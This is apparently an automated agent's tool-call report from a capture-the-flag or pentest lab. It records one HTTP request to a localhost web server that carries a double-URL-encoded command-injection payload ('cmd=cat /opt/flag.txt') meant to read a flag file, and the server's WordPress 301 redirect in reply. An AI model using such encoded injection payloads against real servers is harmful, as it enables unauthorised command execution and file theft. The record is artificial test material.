# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-6
- **Identifier**: url_encoding_double_injection
- **Call ID**: 3EseOtM57DsnO9GezP7pCLNl7Bt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: cmd=cat%2520%2Fopt%2Fflag.txt
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (206 bytes):
GET /?cmd=cat%252520%252Fopt%252Fflag.txt HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32905 is open
[info] dns: 310ns, connect: 218.104µs, server: 40.923502ms, total: 41.72561ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:206] saved to /home/djx/yakit-projects/temp/http-request-2237050767.txt
[info] response packet [size:279] saved to /home/djx/yakit-projects/temp/http-response-2463642956.txt
[info] response packet (279 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 02:21:16 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/?cmd=cat%252520%252Fopt%252Fflag.txt
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
